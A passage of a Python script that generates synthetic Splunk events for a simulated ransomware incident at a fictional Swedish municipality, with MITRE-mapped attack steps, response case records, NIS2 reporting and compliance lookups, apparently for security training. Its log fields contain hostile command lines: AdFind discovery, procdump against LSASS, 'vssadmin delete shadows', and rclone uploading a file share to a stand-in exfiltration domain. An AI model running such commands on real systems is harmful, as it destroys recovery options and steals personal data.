    signin(mfa_t + i * 75, VICTIM, "Microsoft 365", ATTACKER_IP, country="NL", city="Amsterdam", result="failure",
           mfa="denied", risk="high", ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0",
           reason="MFA nekad av användaren")
signin(mfa_t + 14 * 75 + 40, VICTIM, "Microsoft 365", ATTACKER_IP, country="NL", city="Amsterdam", mfa="approved",
       risk="high", ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0")
step(mfa_t, "Initial åtkomst", "Credential Access", "T1621", "Multi-Factor Authentication Request Generation",
     "14 nekade MFA-förfrågningar på 18 minuter, sedan godkänd. Inloggning från Nederländerna.", "Entra ID")

# 3. Mailbox persistence
ev(mfa_t + 22 * MIN, "nis2:o365", "o365:management:activity", "office365", Operation="New-InboxRule",
   UserId=f"{VICTIM}@{DOMAIN}", user=VICTIM, ClientIP=ATTACKER_IP, Workload="Exchange", ResultStatus="Succeeded",
   Parameters="Name=.; SubjectContainsWords=lön,lösenord,IT; MoveToFolder=RSS-flöden; MarkAsRead=True")
for i in range(40):
    ev(mfa_t + 25 * MIN + i * 30, "nis2:o365", "o365:management:activity", "office365", Operation="MailItemsAccessed",
       UserId=f"{VICTIM}@{DOMAIN}", user=VICTIM, ClientIP=ATTACKER_IP, Workload="Exchange", ResultStatus="Succeeded")
step(mfa_t + 22 * MIN, "Persistens", "Defense Evasion", "T1564.008", "Hide Artifacts: Email Hiding Rules",
     "Inkorgsregel döljer svar om lön och lösenord. 40 e-postobjekt läses från angriparens IP.", "Microsoft 365")

# 4. VPN with valid credentials, no MFA on VPN
vpn_t = mfa_t + 55 * MIN
ev(vpn_t, "nis2:fortigate", "fortigate:event", "FW-EDGE01", type="event", subtype="vpn", action="tunnel-up", user=VICTIM,
   src_ip=ATTACKER_IP, src_country="Netherlands", assigned_ip=VPN_POOL_IP, vpn_type="ssl-web", mfa="none", result="success")
step(vpn_t, "Initial åtkomst", "Initial Access", "T1133", "External Remote Services",
     "SSL-VPN-inloggning med stulna uppgifter. VPN saknar MFA och FortiOS är opatchad (CVE-2024-21762).", "FortiGate")

# 5. Discovery
disc_t = vpn_t + 35 * MIN
for i, (cmd, img) in enumerate([("nltest /dclist:storvik.example", "nltest.exe"), ("net group \"Domain Admins\" /domain", "net.exe"),
                                ("AdFind.exe -f (objectcategory=computer) -csv name", "AdFind.exe"),
                                ("AdFind.exe -f (servicePrincipalName=*) -csv", "AdFind.exe")]):
    sysmon(disc_t + i * 4 * MIN, VICTIM_PC, 1, "Process Create", process=f"C:\\Users\\{VICTIM}\\AppData\\Local\\Temp\\{img}" if img == "AdFind.exe" else f"C:\\Windows\\System32\\{img}",
           process_name=img, parent_process_name="cmd.exe", CommandLine=cmd, user=f"STORVIK\\{VICTIM}", src_ip=VPN_POOL_IP)
step(disc_t, "Spaning", "Discovery", "T1087.002", "Account Discovery: Domain Account",
     "AdFind och nltest kartlägger domänen, administratörsgrupper och tjänstekonton.", "Sysmon")

# 6. Kerberoasting
kerb_t = disc_t + 40 * MIN
for i, spn in enumerate(["MSSQLSvc/srv-sql01.storvik.example:1433", "backup/srv-veeam01.storvik.example",
                         "HTTP/srv-socsys01.storvik.example", "svc_print/srv-print01", "HTTP/srv-web01",
                         "MSSQLSvc/srv-eko01:1433", "HTTP/srv-hr01", "ldap/srv-gis01"] * 4):
    win(kerb_t + i * 9, "SRV-DC01", 4769, "A Kerberos service ticket was requested", user=VICTIM, src_ip=VPN_POOL_IP,
        ServiceName=spn, TicketEncryptionType="0x17", action="success")
step(kerb_t, "Rättighetseskalering", "Credential Access", "T1558.003", "Steal or Forge Kerberos Tickets: Kerberoasting",
     "32 tjänstebiljetter med svag RC4-kryptering begärs. Lösenordet för svc_backup knäcks offline.", "Windows Security")

# 7. Lateral movement with svc_backup + new admin account
lat_t = -30 * H
for i, (h, lt) in enumerate([("SRV-JUMP01", 10), ("SRV-FIL01", 3), ("SRV-FIL02", 3), ("SRV-VEEAM01", 10), ("SRV-SQL01", 3),
                             ("SRV-SOCSYS01", 3)]):
    win(lat_t + i * 11 * MIN, h, 4624, "An account was successfully logged on", user="svc_backup", src_ip=VPN_POOL_IP,
        LogonType=lt, action="success", AuthenticationPackage="NTLM")
    if lt == 3:
        win(lat_t + i * 11 * MIN + 20, h, 7045, "A service was installed in the system", user="svc_backup",
            ServiceName="PSEXESVC", ServiceFileName="%SystemRoot%\\PSEXESVC.exe", action="created")
win(lat_t + 75 * MIN, "SRV-DC01", 4720, "A user account was created", user="svc_backup", TargetUserName="adm-support2",
    action="created")
win(lat_t + 76 * MIN, "SRV-DC01", 4728, "A member was added to a security-enabled global group", user="svc_backup",
    TargetUserName="adm-support2", Group_Name="Domain Admins", action="modified")
step(lat_t, "Lateral rörelse", "Lateral Movement", "T1021.002", "Remote Services: SMB/Windows Admin Shares",
     "svc_backup loggar in via RDP/SMB på 6 servrar (PsExec). Kontot adm-support2 skapas och läggs i Domain Admins.",
     "Windows Security")

# 8. Credential dumping; EDR medium alert not triaged
dump_t = -28 * H
sysmon(dump_t, "SRV-FIL01", 10, "Process accessed", process_name="procdump64.exe", TargetImage="C:\\Windows\\System32\\lsass.exe",
       GrantedAccess="0x1FFFFF", user="STORVIK\\adm-support2")
ev(dump_t + 40, "nis2:edr", "edr:alerts", "edr-console", alert_id="EDR-20311", signature="Åtkomst till LSASS-minne (credential dumping)",
   severity="medium", technique_id="T1003.001", dest="SRV-FIL01", user="adm-support2", file_name="procdump64.exe",
   status="Ny – ej hanterad", action="detected")
step(dump_t, "Rättighetseskalering", "Credential Access", "T1003.001", "OS Credential Dumping: LSASS Memory",
     "procdump mot LSASS på SRV-FIL01. EDR larmar (medel) men larmet hanteras inte. Missat tillfälle 28 h före kryptering.",
     "EDR, Sysmon")

# 9. Inhibit recovery on backup server (no EDR on SRV-VEEAM01)
inh_t = -9 * H
win(inh_t, "SRV-VEEAM01", 7036, "The Veeam Backup Service service entered the stopped state", user="adm-support2",
    ServiceName="VeeamBackupSvc", action="stopped")
sysmon(inh_t + 3 * MIN, "SRV-VEEAM01", 1, "Process Create", process="C:\\Windows\\System32\\vssadmin.exe",
       process_name="vssadmin.exe", parent_process_name="cmd.exe", CommandLine="vssadmin delete shadows /all /quiet",
       user="STORVIK\\adm-support2")
sysmon(inh_t + 5 * MIN, "SRV-FIL01", 1, "Process Create", process="C:\\Windows\\System32\\vssadmin.exe",
       process_name="vssadmin.exe", parent_process_name="cmd.exe", CommandLine="vssadmin delete shadows /all /quiet",
       user="STORVIK\\adm-support2")
step(inh_t, "Försvarsundvikande", "Impact", "T1490", "Inhibit System Recovery",
     "Backuptjänsten stoppas och skuggkopior raderas. SRV-VEEAM01 saknar EDR. Nattens backupjobb misslyckas.",
     "Windows Security, Backup")

# 10. Exfiltration via rclone
exf_t = -6 * H
sysmon(exf_t - 2 * MIN, "SRV-FIL01", 1, "Process Create", process="C:\\ProgramData\\rc\\rclone.exe", process_name="rclone.exe",
       parent_process_name="cmd.exe", CommandLine=f"rclone.exe copy D:\\Socialtjanst remote:{EXFIL_DOMAIN}/stv --transfers 16",
       user="STORVIK\\adm-support2")
total = 0
for i in range(60):
    gb = R.uniform(0.6, 1.0)
    total += gb
    ev(exf_t + i * 5 * MIN, "nis2:fortigate", "fortigate:traffic", "FW-EDGE01", type="traffic", subtype="forward", action="accept",
       src="SRV-FIL01", src_ip=server_ip["SRV-FIL01"], dest_ip=EXFIL_IP, dest_host=EXFIL_DOMAIN, dest_port=443,
       app="SSL", dest_country="Unknown", bytes_out=int(gb * 1024 ** 3), bytes_in=int(gb * 1024 ** 2 * 8),
       policy="LAN-to-WAN", duration=300)
EXFIL_GB = round(total, 1)
step(exf_t, "Exfiltrering", "Exfiltration", "T1567.002", "Exfiltration to Cloud Storage",
     f"rclone laddar upp {EXFIL_GB} GB från Socialförvaltningens filyta till extern molnlagring under 5 timmar.", "FortiGate, Sysmon")

# 11. Encryption
enc_t = -20 * MIN
for h in ["SRV-FIL01", "SRV-FIL02"]:
    sysmon(enc_t, h, 1, "Process Create", process="C:\\ProgramData\\stl\\storlock.exe", process_name="storlock.exe",
           parent_process_name="PSEXESVC.exe", CommandLine="storlock.exe -path D:\\ -ext .storlock -note LÄS_MIG_STORLOCK.txt",
           user="STORVIK\\adm-support2")
renamed = 0
for i in range(240):
    h = "SRV-FIL01" if i % 3 else "SRV-FIL02"
    n_files = R.randint(600, 900)
    renamed += n_files
    sysmon(enc_t + 60 + i * 5, h, 11, "File created", process_name="storlock.exe", file_count=n_files,
           TargetFilename=f"D:\\{R.choice(['Socialtjanst', 'Gemensam', 'Barnavard', 'Ekonomi'])}\\{R.choice(['Akter', 'Utredningar', 'Beslut', 'Protokoll'])}\\{R.getrandbits(24):06x}.docx.storlock",
           action="renamed", user="STORVIK\\adm-support2")
win(enc_t + 19 * MIN, "SRV-FIL01", 1102, "The audit log was cleared", user="adm-support2", action="cleared")
ev(enc_t + 4 * MIN, "nis2:edr", "edr:alerts", "edr-console", alert_id="EDR-20388", signature="Ransomware-beteende: massförändring av filer",
   severity="critical", technique_id="T1486", dest="SRV-FIL01", user="adm-support2", file_name="storlock.exe",
   status="Eskalerad till incident", action="detected")
ev(enc_t + 6 * MIN, "nis2:edr", "edr:alerts", "edr-console", alert_id="EDR-20389", signature="Ransomware-beteende: massförändring av filer",
   severity="critical", technique_id="T1486", dest="SRV-FIL02", user="adm-support2", file_name="storlock.exe",
   status="Eskalerad till incident", action="detected")
step(enc_t, "Påverkan", "Impact", "T1486", "Data Encrypted for Impact",
     f"Ransomware krypterar cirka {renamed // 1000 * 1000:,} filer på SRV-FIL01/02 och rensar säkerhetsloggen.".replace(",", " "),
     "Sysmon, EDR, Windows Security")

# ---------------------------------------------------------------------------
# Response, case management and NIS2 reporting
# ---------------------------------------------------------------------------

DWELL_MIN = int(-P0 / 60)


def case(off, case_id, title, severity, status, phase, action, actor, role, **kw):
    body = {"case_id": case_id, "title": title, "severity": severity, "status": status, "phase": phase,
            "action": action, "actor": actor, "actor_role": role}
    body.update(kw)
    ev(off, "nis2:case", "itsm:incident", "itsm", **body)


T = "Ransomware – Socialförvaltningen (SRV-FIL01/02)"
case(0, CASE_ID, T, "Kritisk", "Ny", "Upptäckt", "Splunk-larm: massomdöpning av filer på SRV-FIL01/02 (ransomware).",
     "Splunk", "Automatisk detektion", nis2_significant="bedöms", category="Skadlig kod / ransomware", detected_by="Splunk-larm",
     dwell_min=DWELL_MIN, affected_users=len(recips), affected_hosts=8, exfil_gb=EXFIL_GB, encrypted_files=renamed)
RESP = [
    (6 * MIN, "Under utredning", "Analys", "Jourhavande SOC-analytiker kvitterar larmet och bekräftar ransomware.", "Jonas Holm", "SOC-analytiker (jour)"),
    (12 * MIN, "Under utredning", "Analys", "Incidentansvarig utsedd. Incidentprocessen (NIS2) aktiverad.", "Malin Sjöberg", "Incidentansvarig"),
    (25 * MIN, "Begränsning pågår", "Begränsning", "SRV-FIL01 och SRV-FIL02 nätverksisoleras via EDR.", "Jonas Holm", "SOC-analytiker (jour)"),
    (40 * MIN, "Begränsning pågår", "Begränsning", "Konton eva.lindqvist, svc_backup och adm-support2 spärrade. Sessioner återkallade.", "Jonas Holm", "SOC-analytiker (jour)"),
    (55 * MIN, "Begränsning pågår", "Begränsning", f"Blockering av {ATTACKER_IP} och {EXFIL_IP} i brandvägg. SSL-VPN stängd.", "Patrik Lundgren", "Nätverkstekniker"),
    (1 * H + 30 * MIN, "Begränsning pågår", "Begränsning", "IT-chef informerad. Beslut: stäng VPN tills MFA är infört.", "Karin Engström", "IT-chef"),
    (2 * H, "Begränsning pågår", "Analys", f"Analys i Splunk visar initial åtkomst via nätfiske {DWELL_MIN // 60} timmar före upptäckt och exfiltrering av cirka {round(EXFIL_GB)} GB.", "Malin Sjöberg", "Incidentansvarig"),
    (3 * H, "Begränsning pågår", "Bedömning", "CISO bedömer incidenten som betydande enligt NIS2 art. 23 (allvarlig driftstörning i socialtjänsten, personuppgifter berörda).", "Anders Forsberg", "CISO"),
    (3 * H + 20 * MIN, "Begränsning pågår", "Krisledning", "Kommunens krisledningsgrupp sammankallas. Kommundirektör informerad.", "Anders Forsberg", "CISO"),
    (4 * H, "Begränsning pågår", "Kommunikation", "Dataskyddsombud informerat: personuppgiftsincident. Rapport till IMY inom 72 h.", "Lena Dahl", "Dataskyddsombud"),
    (6 * H, "Utrotning pågår", "Utrotning", "Lösenordsbyte för alla privilegierade konton och tjänstekonton. krbtgt återställs två gånger.", "Karin Engström", "IT-chef"),
    (8 * H, "Utrotning pågår", "Utrotning", "Sökning efter IOC (storlock.exe, rclone.exe, AdFind.exe) i alla system via Splunk/EDR: inga fler träffar.", "Jonas Holm", "SOC-analytiker"),
    (9 * H, "Utrotning pågår", "Kommunikation", "Pressmeddelande och information till personal. Socialtjänsten går över till reservrutiner (papper).", "Kommunikationschef", "Kommunikation"),
    (19 * H, "Utrotning pågår", "Rapportering", "Tidig varning skickad till CERT-SE (inom 24 h).", "Anders Forsberg", "CISO"),
    (20 * H + 30 * MIN, "Återställning pågår", "Återställning", "Beslut: återställning från immutabel kopia (extern sajt). RPO cirka 22 h.", "Karin Engström", "IT-chef"),
    (24 * H, "Återställning pågår", "Återställning", "SRV-SOCSYS01 och databaser återställda till ny, härdad miljö.", "Karin Engström", "IT-chef"),
    (28 * H + 30 * MIN, "Återställning pågår", "Återställning", "Verksamhetssystem socialtjänst åter i drift för handläggare.", "Karin Engström", "IT-chef"),
    (33 * H, "Återställning pågår", "Rapportering", "Utkast till incidentanmälan (72 h) granskat av kommunledning.", "Anders Forsberg", "CISO"),
    (36 * H, "Återställning pågår", "Återställning", "Filtjänster återställda. Verifiering av dataintegritet pågår.", "Karin Engström", "IT-chef"),
    (40 * H, "Återställning pågår", "Rapportering", "Personuppgiftsincident anmäld till IMY.", "Lena Dahl", "Dataskyddsombud"),
]
for off, status, phase, action, actor, role in RESP:
    case(off, CASE_ID, T, "Kritisk", status, phase, action, actor, role, nis2_significant="ja" if off >= 3 * H else "bedöms",
         category="Skadlig kod / ransomware", detected_by="Splunk-larm")

ev(25 * MIN, "nis2:edr", "edr:alerts", "edr-console", alert_id="EDR-20390", signature="Nätverksisolering aktiverad",
   severity="informational", technique_id="", dest="SRV-FIL01", user="jonas.holm", status="Åtgärd", action="contained")
ev(26 * MIN, "nis2:edr", "edr:alerts", "edr-console", alert_id="EDR-20391", signature="Nätverksisolering aktiverad",
   severity="informational", technique_id="", dest="SRV-FIL02", user="jonas.holm", status="Åtgärd", action="contained")
for i, u in enumerate([VICTIM, "svc_backup", "adm-support2"]):
    win(40 * MIN + i * 30, "SRV-DC01", 4725, "A user account was disabled", user="jonas.holm", TargetUserName=u, action="disabled")
for i, ip in enumerate([ATTACKER_IP, EXFIL_IP]):
    ev(55 * MIN + i * 60, "nis2:fortigate", "fortigate:event", "FW-EDGE01", type="event", subtype="system", action="policy-change",
       user="patrik.lundgren", msg=f"Adress {ip} tillagd i Block-Hot", dest_ip=ip)
for i, sysname in enumerate(["SRV-SOCSYS01", "SRV-SQL01", "SRV-FIL01", "SRV-FIL02"]):
    st = 20 * H + 45 * MIN + i * 2 * H
    ev(st, "nis2:backup", "backup:jobs", "SRV-BACKUP-OFF", job_name=f"Återställning - {sysname}", protected_system=sysname,
       backup_server="SRV-BACKUP-OFF", status="Restore started", message="Återställning från immutabel kopia startad",
       size_gb=round(R.uniform(80, 900), 1), duration_min=0, immutable="ja")
    ev(st + (3 + i * 3) * H, "nis2:backup", "backup:jobs", "SRV-BACKUP-OFF", job_name=f"Återställning - {sysname}",
       protected_system=sysname, backup_server="SRV-BACKUP-OFF", status="Restore completed",
       message="Återställning slutförd och verifierad", size_gb=0, duration_min=(3 + i * 3) * 60, immutable="ja")


def report(off, rtype, name, status, recipient, deadline_h, actor, summary):
    ev(off, "nis2:reporting", "nis2:reporting", "itsm", case_id=CASE_ID, report_type=rtype, report_name=name, status=status,
       recipient=recipient, deadline_hours=deadline_h, actor=actor, summary=summary)


report(3 * H, "bedomning", "Bedömning av betydande incident", "Klar", "Kommunledning", 24, "CISO",
       "Allvarlig driftstörning i socialtjänsten och misstänkt röjande av personuppgifter. Uppfyller kriterierna för betydande incident.")
report(19 * H, "tidig_varning", "Tidig varning (24 h)", "Skickad", "CERT-SE", 24, "CISO",
       "Misstänkt ransomware med initial åtkomst via nätfiske. Misstänkt avsiktlig och olaglig handling. Ingen känd gränsöverskridande påverkan.")
report(21 * H, "incidentanmalan", "Incidentanmälan (72 h)", "Utkast", "CERT-SE", 72, "CISO",
       "Uppdaterad bedömning av allvarlighetsgrad, påverkan och indikatorer (IOC).")
report(20 * H, "imy", "Personuppgiftsincident (GDPR art. 33)", "Utkast", "IMY", 72, "Dataskyddsombud",
       f"Personuppgifter inom socialtjänsten kan ha exfiltrerats (cirka {round(EXFIL_GB)} GB).")
report(40 * H, "imy", "Personuppgiftsincident (GDPR art. 33)", "Skickad", "IMY", 72, "Dataskyddsombud",
       "Anmälan inskickad med preliminär omfattning.")
report(22 * H, "slutrapport", "Slutrapport (1 månad)", "Planerad", "CERT-SE", 72 + 30 * 24, "CISO",
       "Grundorsak, åtgärder och gränsöverskridande påverkan. Lämnas senast en månad efter incidentanmälan.")

# Earlier, smaller incidents for KPI context (MTTD/MTTR)
OTHER = [
    ("INC-0398", "Nätfiskekampanj blockerad", "Låg", -13 * DAY + 3 * H, 20, 95, "Nätfiske", "E-postgateway"),
    ("INC-0401", "Skadlig kod på elevdator", "Medel", -11 * DAY + 9 * H, 45, 300, "Skadlig kod", "EDR"),
    ("INC-0403", "Förlorad bärbar dator (krypterad)", "Låg", -9 * DAY + 7 * H, 180, 600, "Förlust av utrustning", "Anmälan från användare"),
    ("INC-0405", "Överbelastningsattack mot e-tjänster", "Medel", DDOS_START, 6, 85, "DDoS", "Tillgänglighetsövervakning"),
    ("INC-0407", "Felaktig behörighet i HR-systemet", "Låg", -4 * DAY + 8 * H, 1440, 2880, "Behörighet", "Intern granskning"),
    ("INC-0409", "Misstänkt kontoövertagande, konto spärrat", "Medel", -3 * DAY + 10 * H, 35, 150, "Kontoövertagande", "Splunk-larm"),
]
for cid, title, sev, off, mttd, mttr, cat, det in OTHER:
    case(off, cid, title, sev, "Ny", "Upptäckt", "Ärende skapat", "SOC", "SOC-analytiker", nis2_significant="nej",
         category=cat, detected_by=det, dwell_min=mttd)
    case(off + mttr * MIN, cid, title, sev, "Stängd", "Lärdomar", "Ärende stängt", "SOC", "SOC-analytiker",
         nis2_significant="nej", category=cat, detected_by=det)

# ---------------------------------------------------------------------------
# Static lookups
# ---------------------------------------------------------------------------

SUPPLIERS = [
    ("VerksamhetsData AB", "Verksamhetssystem socialtjänst", "Hög", "nej", "2025-03-11", "Hög", "48 h"),
    ("Nordic Backup AB", "Backup och immutabel kopia", "Hög", "ja", "2026-02-02", "Medel", "24 h"),
    ("NätSäkerhet AB", "Brandvägg, VPN och nätverksdrift", "Hög", "ja", "2026-05-20", "Medel", "24 h"),
    ("VattenAutomation AB", "SCADA dricksvatten", "Hög", "nej", "2024-11-08", "Hög", "Ej avtalat"),
    ("Webbpartner Norr AB", "E-tjänsteportalen", "Hög", "ja", "2026-01-15", "Låg", "24 h"),
    ("EkonomiMoln AB", "Ekonomisystem (SaaS)", "Medel", "ja", "2025-09-30", "Låg", "72 h"),
    ("LönePartner AB", "Lön och HR (SaaS)", "Medel", "nej", "2025-06-12", "Medel", "Ej avtalat"),
    ("EduSystem AB", "Skolplattformen", "Medel", "nej", "2025-08-21", "Medel", "72 h"),
    ("Microsoft", "Microsoft 365 och Entra ID", "Hög", "ja", "2026-04-01", "Låg", "Enligt DPA"),
    ("TrygghetsTeknik AB", "Trygghetslarm (vård och omsorg)", "Hög", "nej", "2024-10-02", "Hög", "Ej avtalat"),
    ("PrintService AB", "Utskriftstjänst", "Låg", "nej", "2023-12-01", "Låg", "Ej avtalat"),
    ("Kommunal IT-drift Region", "Stadsnät och fiber", "Hög", "ja", "2026-03-10", "Låg", "24 h"),
    ("GIS-Konsult AB", "GIS-tjänster", "Låg", "nej", "2024-05-05", "Låg", "Ej avtalat"),
    ("SOC-partner AB", "Extern SOC (dagtid)", "Hög", "ja", "2026-06-01", "Låg", "4 h"),
]


def pct(rows, field):
    return round(100 * sum(1 for r in rows if r[field] == "ja") / len(rows))


TRAIN_ALL = pct(people, "training_completed")
TRAIN_SOF = pct([u for u in people if u["dept_code"] == "SOF"], "training_completed")
MFA_ALL = pct(people, "mfa_enrolled")
HIGH_SUPPLIERS = [x for x in SUPPLIERS if x[2] == "Hög"]
NO_CLAUSE = sum(1 for x in HIGH_SUPPLIERS if x[3] == "nej")

ART21_SHORT = {
    "21.2a": "Riskanalys", "21.2b": "Incidenthantering", "21.2c": "Kontinuitet och backup", "21.2d": "Leveranskedjan",
    "21.2e": "Sårbarhetshantering", "21.2f": "Uppföljning", "21.2g": "Cyberhygien", "21.2h": "Kryptering",
    "21.2i": "Åtkomstkontroll", "21.2j": "MFA", "20": "Ledningens ansvar", "23": "Rapportering",
}
ART21 = [
    ("21.2a", "Riskanalys och säkerhetspolicyer", "Policy för informationssäkerhet och riskanalys", 3, 4, "CISO",
     "Riskanalys 2026 genomförd. Saknar systematisk koppling till tillgångsregistret.", "nis2_assets"),
    ("21.2b", "Incidenthantering", "Upptäckt, analys, begränsning och rapportering av incidenter", 3, 4, "Incidentansvarig",
     "Splunk-larm och jour fungerar. Medelstort EDR-larm hanterades inte (28 h före kryptering).", "nis2:case, nis2:edr"),
    ("21.2c", "Kontinuitet, backup och krishantering", "Driftkontinuitet, backup, återställning och krishantering", 3, 4, "IT-chef",
     "Immutabel kopia möjliggjorde återställning. Backupservern saknade EDR och är sårbar.", "nis2:backup"),
    ("21.2d", "Säkerhet i leveranskedjan", "Säkerhet i relationer med leverantörer", 2, 4, "Inköpschef",
     f"{NO_CLAUSE} av {len(HIGH_SUPPLIERS)} leverantörer med hög kritikalitet saknar NIS2-klausul om incidentrapportering.", "nis2_suppliers"),
    ("21.2e", "Säker anskaffning, utveckling och sårbarhetshantering", "Sårbarhetshantering och patchning", 2, 4, "IT-chef",
     "Kritiska sårbarheter i VPN och backup öppna längre än SLA (14 dagar).", "nis2:vuln"),
    ("21.2f", "Utvärdering av åtgärdernas effektivitet", "Mätning och uppföljning av säkerhetsåtgärder", 2, 4, "CISO",
     "Nyckeltal i Splunk sedan 2026. Saknar regelbunden ledningsrapportering.", "Splunk-dashboards"),
    ("21.2g", "Cyberhygien och utbildning", "Grundläggande cyberhygien och säkerhetsutbildning", 2, 4, "HR-chef",
     f"Utbildning genomförd av {TRAIN_ALL} % av medarbetarna. Socialförvaltningen {TRAIN_SOF} %.", "nis2_identities"),
    ("21.2h", "Kryptografi och kryptering", "Policy för kryptering", 3, 4, "IT-chef",
     "Diskkryptering på klienter. TLS 1.0 kvar på två system.", "nis2:vuln"),
    ("21.2i", "Personalsäkerhet, åtkomstkontroll och tillgångar", "Behörighetsstyrning och tillgångsförvaltning", 3, 4, "IT-chef",
     "Tjänstekonto med svagt lösenord och SPN (Kerberoasting). Tillgångsregister finns.", "nis2:wineventlog"),
    ("21.2j", "Flerfaktorsautentisering och säker kommunikation", "MFA och säker kommunikation", 2, 5, "IT-chef",
     f"MFA-registrering {MFA_ALL} %. SSL-VPN saknade MFA. Push utan nummermatchning.", "nis2:idp:signin, nis2:fortigate"),
    ("20", "Styrning och ledningens ansvar", "Ledningen godkänner och övervakar åtgärder samt genomgår utbildning", 2, 4, "Kommundirektör",
     "Kommunstyrelsen informerad. Ledningsutbildning planerad till Q1.", "Protokoll"),
    ("23", "Rapporteringsskyldighet", "Tidig varning 24 h, incidentanmälan 72 h, slutrapport 1 månad", 4, 5, "CISO",
     "Tidig varning skickad inom 24 h. Incidentanmälan pågår.", "nis2:reporting"),
]



ART21_PLAN = {
    "21.2a": ("Koppla riskanalys till tillgångsregister och kritiska tjänster", "2027 Q2", "nej"),
    "21.2b": ("Triage-SLA 1 h för medel- och högallvarliga larm dygnet runt", "2027 Q1", "ja"),
    "21.2c": ("EDR och härdning på backupserver, återställningsövning per kvartal", "2027 Q1", "ja"),
    "21.2d": ("NIS2-klausul om incidentrapportering i alla kritiska avtal", "2027 Q3", "nej"),
    "21.2e": ("Patch-SLA 7 dagar för kritiska sårbarheter i internetexponerade system", "2027 Q1", "ja"),
    "21.2f": ("Kvartalsvis rapport till kommunstyrelsen från Splunk", "2027 Q1", "nej"),
    "21.2g": ("Obligatorisk nätfiskeutbildning, prioritet Socialförvaltningen", "2027 Q1", "ja"),
    "21.2h": ("Avveckla TLS 1.0/1.1", "2027 Q2", "nej"),
    "21.2i": ("gMSA för tjänstekonton, AES-krav i Kerberos, nivåindelad administration", "2027 Q2", "ja"),
    "21.2j": ("MFA med nummermatchning på VPN och alla externa tjänster", "Pågår", "ja"),
    "20": ("Ledningsutbildning i NIS2 för kommunstyrelse och ledningsgrupp", "2027 Q1", "nej"),
    "23": ("Öva rapporteringsflödet (24/72 h) två gånger per år", "2027 Q2", "nej"),
}


def write_csv(name, rows, fields):
    path = os.path.join(LOOKUP_DIR, name)
    with open(path, "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=fields, lineterminator="\n")
        w.writeheader()
        for r in rows:
            w.writerow(r)


def main():
    os.makedirs(LOOKUP_DIR, exist_ok=True)
    events.sort(key=lambda e: e[0])
    buf = io.StringIO()
    w = csv.writer(buf, lineterminator="\n")
    w.writerow(["off", "st", "src", "host", "raw"])
    for off, st, src, host, body in events:
        if START <= off <= END:
            w.writerow([off, st, src, host, json.dumps(body, ensure_ascii=False, separators=(",", ":"))])
    with gzip.GzipFile(os.path.join(LOOKUP_DIR, "nis2_seed_events.csv.gz"), "wb", mtime=0) as gz:
        gz.write(buf.getvalue().encode("utf-8"))

    write_csv("nis2_assets.csv", assets, ["asset", "ip", "category", "role", "department", "criticality",
                                          "essential_service", "edr_installed", "os", "backup_policy", "supplier", "owner"])
    write_csv("nis2_identities.csv", users, ["user", "full_name", "department", "dept_code", "title", "account_type",
                                             "privileged", "mfa_enrolled", "training_completed"])
    write_csv("nis2_suppliers.csv", [dict(zip(["supplier", "service", "criticality", "nis2_clause", "last_review",
                                               "risk_class", "incident_notification_sla"], s)) for s in SUPPLIERS],
              ["supplier", "service", "criticality", "nis2_clause", "last_review", "risk_class", "incident_notification_sla"])
    art_rows = []
    for a in ART21:
        row = dict(zip(["control_id", "control", "description", "maturity", "target", "owner", "assessment", "evidence"], a))
        row["planned_action"], row["due"], row["incident_gap"] = ART21_PLAN[a[0]]
        row["short_name"] = ART21_SHORT[a[0]]
        art_rows.append(row)
    write_csv("nis2_art21_controls.csv", art_rows,
              ["control_id", "control", "description", "maturity", "target", "owner", "assessment", "evidence",
               "planned_action", "due", "incident_gap", "short_name"])
    write_csv("nis2_mitre_chain.csv", [{k: v for k, v in c.items()} for c in chain],
              ["step", "off", "phase", "tactic", "technique_id", "technique", "description", "data_source"])
    write_csv("nis2_services.csv", [dict(zip(["service", "essential_service", "department", "rto_hours", "host"],
                                             (s[0], s[1], DEPT_BY_CODE[s[2]], s[3], s[4]))) for s in SERVICES],
              ["service", "essential_service", "department", "rto_hours", "host"])

    by_st = {}
    for e in events:
        by_st[e[1]] = by_st.get(e[1], 0) + 1
    print(f"events: {len(events)}  dwell_min: {DWELL_MIN}  exfil_gb: {EXFIL_GB}  files: {renamed}")
    for k in sorted(by_st):
        print(f"  {k:24s} {by_st[k]}")


if __name__ == "__main__":
    main()
